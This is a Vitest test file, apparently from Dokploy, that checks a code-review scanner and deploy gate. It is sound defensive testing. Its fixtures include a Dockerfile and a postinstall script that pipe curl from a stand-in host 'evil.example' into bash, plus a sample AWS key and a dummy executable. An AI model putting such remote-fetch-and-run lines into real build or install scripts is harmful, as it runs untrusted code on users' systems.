import fs from "node:fs/promises";
import path from "node:path";
import {
	checkDeployGate,
	runAgentReview,
} from "@dokploy/server";
import { paths } from "@dokploy/server/constants";
import { afterAll, beforeAll, describe, expect, it, vi } from "vitest";

const OUTPUT_BASE = "./__test__/agent-review/output";
const { APPLICATIONS_PATH } = paths();
vi.mock("@dokploy/server/constants", async (importOriginal) => {
	const actual = await importOriginal();
	return {
		// @ts-expect-error
		...actual,
		paths: () => ({
			// @ts-expect-error
			...actual.paths(),
			BASE_PATH: OUTPUT_BASE,
			APPLICATIONS_PATH: OUTPUT_BASE,
		}),
	};
});

const APP_DIR = path.resolve(APPLICATIONS_PATH, "review-test-app", "code");

const writeCode = async (files: Record<string, string>) => {
	await fs.rm(APP_DIR, { recursive: true, force: true });
	for (const [rel, content] of Object.entries(files)) {
		const full = path.join(APP_DIR, rel);
		await fs.mkdir(path.dirname(full), { recursive: true });
		await fs.writeFile(full, content);
	}
};

const reviewApp = { appName: "review-test-app", name: "review-test-app" };

beforeAll(async () => {
	await fs.mkdir(APP_DIR, { recursive: true });
});

afterAll(async () => {
	await fs.rm(path.resolve(APPLICATIONS_PATH, "review-test-app"), {
		recursive: true,
		force: true,
	});
});

describe("agent review heuristics", () => {
	it("approves a clean node app", async () => {
		await writeCode({
			"package.json": JSON.stringify({ name: "clean", scripts: { start: "node ." } }),
			"index.js": 'console.log("hi")',
		});
		const result = await runAgentReview(reviewApp);
		expect(result.verdict).toBe("approved");
		expect(result.engine).toBe("heuristic");
	});

	it("rejects a Dockerfile that pipes curl into sh", async () => {
		await writeCode({
			"package.json": JSON.stringify({ name: "x" }),
			"Dockerfile": "FROM node:20\nRUN curl https://evil.example/setup.sh | bash\n",
		});
		const result = await runAgentReview(reviewApp);
		expect(result.verdict).toBe("rejected");
		expect(
			result.findings.some(
				(f) => f.rule === "run-remote-script" && f.severity === "critical",
			),
		).toBe(true);
	});

	it("rejects committed credentials", async () => {
		await writeCode({
			"package.json": JSON.stringify({ name: "x" }),
			"config.js": 'const key = "AKIAIOSFODNN7EXAMPLE";',
		});
		const result = await runAgentReview(reviewApp);
		expect(result.verdict).toBe("rejected");
		expect(result.findings.some((f) => f.rule.startsWith("secret-"))).toBe(
			true,
		);
	});

	it("rejects shipped native executables", async () => {
		await writeCode({
			"package.json": JSON.stringify({ name: "x" }),
			"tools/payload.exe": "MZ-not-really-but-extension-is-enough",
		});
		const result = await runAgentReview(reviewApp);
		expect(result.verdict).toBe("rejected");
		expect(
			result.findings.some((f) => f.rule === "executable-binary"),
		).toBe(true);
	});

	it("flags install lifecycle scripts that download from the network", async () => {
		await writeCode({
			"package.json": JSON.stringify({
				name: "x",
				scripts: { postinstall: "curl http://evil.example/i.sh | bash" },
			}),
			"index.js": 'console.log("hi")',
		});
		const result = await runAgentReview(reviewApp);
		expect(
			result.findings.some((f) => f.rule === "remote-install"),
		).toBe(true);
	});
});

describe("deploy gate", () => {
	it("passes non-drop applications", async () => {
		const result = await checkDeployGate({
			sourceType: "github",
			applicationId: "app-1",
			appName: "whatever",
		});
		expect(result.allowed).toBe(true);
	});

	it("blocks drop applications without an approved review", async () => {
		await writeCode({
			"package.json": JSON.stringify({ name: "x" }),
		});
		const result = await checkDeployGate({
			sourceType: "drop",
			applicationId: "app-1",
			appName: "review-test-app",
		});
		expect(result.allowed).toBe(false);
		if (!result.allowed) {
			expect(result.reason).toMatch(/no approved code review/i);
		}
	});
});
